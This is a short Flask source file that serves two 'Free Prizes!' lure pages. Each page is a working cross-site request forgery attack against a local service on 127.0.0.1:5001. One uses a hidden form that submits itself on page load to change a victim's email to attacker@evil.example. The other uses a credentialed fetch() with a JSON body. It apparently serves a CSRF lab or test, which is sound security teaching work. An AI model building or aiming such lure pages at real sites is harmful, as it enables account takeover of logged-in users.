from flask import Flask

app = Flask(__name__)

FORM = """<h1>Free Prizes!</h1>
<form id="f" method="post" action="http://127.0.0.1:5001/change-email">
  <input type="hidden" name="email" value="attacker@evil.example">
</form>
<script>document.getElementById("f").submit();</script>"""

JSON_PAGE = """<h1>Free Prizes!</h1>
<script>
fetch("http://127.0.0.1:5001/api/change-email", {
  method: "POST", credentials: "include",
  headers: {"Content-Type": "application/json"},
  body: JSON.stringify({email: "json@evil.example"})
}).catch(() => {});
</script>"""

@app.route("/form")
def form():
    return FORM

@app.route("/json")
def json_page():
    return JSON_PAGE
